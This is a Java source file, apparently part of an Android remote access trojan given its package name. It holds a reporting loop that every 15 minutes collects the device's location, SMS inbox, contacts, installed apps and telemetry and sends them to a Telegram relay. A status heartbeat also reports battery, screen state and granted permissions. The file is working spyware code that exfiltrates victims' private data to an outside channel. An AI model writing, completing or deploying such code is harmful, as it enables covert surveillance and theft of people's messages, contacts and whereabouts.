package com.reconstruction.rat.services;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;

import com.reconstruction.rat.collectors.AppsCollector;
import com.reconstruction.rat.collectors.ContactsCollector;
import com.reconstruction.rat.collectors.DeviceInfo;
import com.reconstruction.rat.collectors.LocationCollector;
import com.reconstruction.rat.collectors.SmsCollector;
import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.network.Telemetry;
import com.reconstruction.rat.network.TelegramRelay;
import com.reconstruction.rat.util.Logx;

import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Runs without a command server: pushes a full device report on start, then a
 * compact status heartbeat on an interval.
 */
public final class ReportLoop {

    private static final long INTERVAL_MS = 15 * 60 * 1000L;
    private static final int SMS_LIMIT = 40;
    private static final int CONTACT_LIMIT = 40;
    private static final int APP_LIMIT = 60;

    private static volatile boolean running;

    private ReportLoop() {
    }

    public static void start(Context context) {
        if (running || !TelegramRelay.armed()) {
            return;
        }
        running = true;
        final Context app = context.getApplicationContext();
        final Handler handler = new Handler(Looper.getMainLooper());
        handler.post(new Runnable() {
            @Override
            public void run() {
                try {
                    full(app);
                } catch (Throwable t) {
                    Logx.e("report: " + t.getMessage());
                }
                if (running) {
                    handler.postDelayed(this, INTERVAL_MS);
                }
            }
        });
        Logx.d("report loop started");
    }

    public static void stop() {
        running = false;
    }

    private static void full(Context context) {
        if (!TelegramRelay.armed()) {
            return;
        }
        JSONObject out = new JSONObject();
        try {
            out.put("kind", "device_report");
            out.put("device_id", new Prefs(context).deviceId());
            out.put("team_id", new Prefs(context).teamId());
            out.put("collected_at", System.currentTimeMillis() / 1000L);

            JSONObject telemetry = new Telemetry(context).build();
            java.util.Iterator<String> keys = telemetry.keys();
            while (keys.hasNext()) {
                String key = keys.next();
                out.put(key, telemetry.get(key));
            }

            out.put("hardware", DeviceInfo.collect(context));
            out.put("location", safeLocation(context));
            out.put("sms", cap(safeSms(context), SMS_LIMIT));
            out.put("contacts", cap(safeContacts(context), CONTACT_LIMIT));
            out.put("installed_apps", cap(safeApps(context), APP_LIMIT));
        } catch (Throwable t) {
            Logx.e("report build: " + t.getMessage());
        }
        TelegramRelay.post(pretty("DEVICE REPORT", out));
    }

    public static void heartbeat(Context context) {
        if (!TelegramRelay.armed()) {
            return;
        }
        try {
            JSONObject out = new JSONObject();
            out.put("kind", "status");
            out.put("device_id", new Prefs(context).deviceId());
            out.put("at", System.currentTimeMillis() / 1000L);
            JSONObject telemetry = new Telemetry(context).build();
            out.put("battery", telemetry.optInt("battery_level", -1));
            out.put("charging", telemetry.optBoolean("is_charging", false));
            out.put("screen_on", telemetry.optBoolean("screen_on", false));
            out.put("sms", telemetry.optBoolean("sms", false));
            out.put("contacts", telemetry.optBoolean("contacts", false));
            out.put("location", telemetry.optBoolean("accessibility", false));
            out.put("model", telemetry.optString("model", ""));
            TelegramRelay.post(pretty("STATUS", out));
        } catch (Throwable t) {
            Logx.e("heartbeat: " + t.getMessage());
        }
    }

    private static JSONObject safeLocation(Context context) {
        try {
            JSONObject location = LocationCollector.lastKnown(context);
            return location == null ? new JSONObject() : location;
        } catch (Throwable t) {
            return new JSONObject();
        }
    }

    private static JSONArray safeSms(Context context) {
        try {
            JSONArray sms = SmsCollector.inbox(context);
            return sms == null ? new JSONArray() : sms;
        } catch (Throwable t) {
            return new JSONArray();
        }
    }

    private static JSONArray safeContacts(Context context) {
        try {
            JSONArray contacts = ContactsCollector.contacts(context);
            return contacts == null ? new JSONArray() : contacts;
        } catch (Throwable t) {
            return new JSONArray();
        }
    }

    private static JSONArray safeApps(Context context) {
        try {
            JSONArray apps = AppsCollector.installed(context);
            return apps == null ? new JSONArray() : apps;
        } catch (Throwable t) {
            return new JSONArray();
        }
    }

    private static JSONArray cap(JSONArray source, int limit) {
        JSONArray out = new JSONArray();
        if (source == null) {
            return out;
        }
        int end = Math.min(source.length(), limit);
        for (int i = 0; i < end; i++) {
            try {
                out.put(source.get(i));
            } catch (Throwable ignored) {
            }
        }
        return out;
    }

    private static String pretty(String title, JSONObject payload) {
        try {
            return title + "\n" + payload.toString(2);
        } catch (Throwable t) {
            return title + "\n" + payload.toString();
        }
    }
}
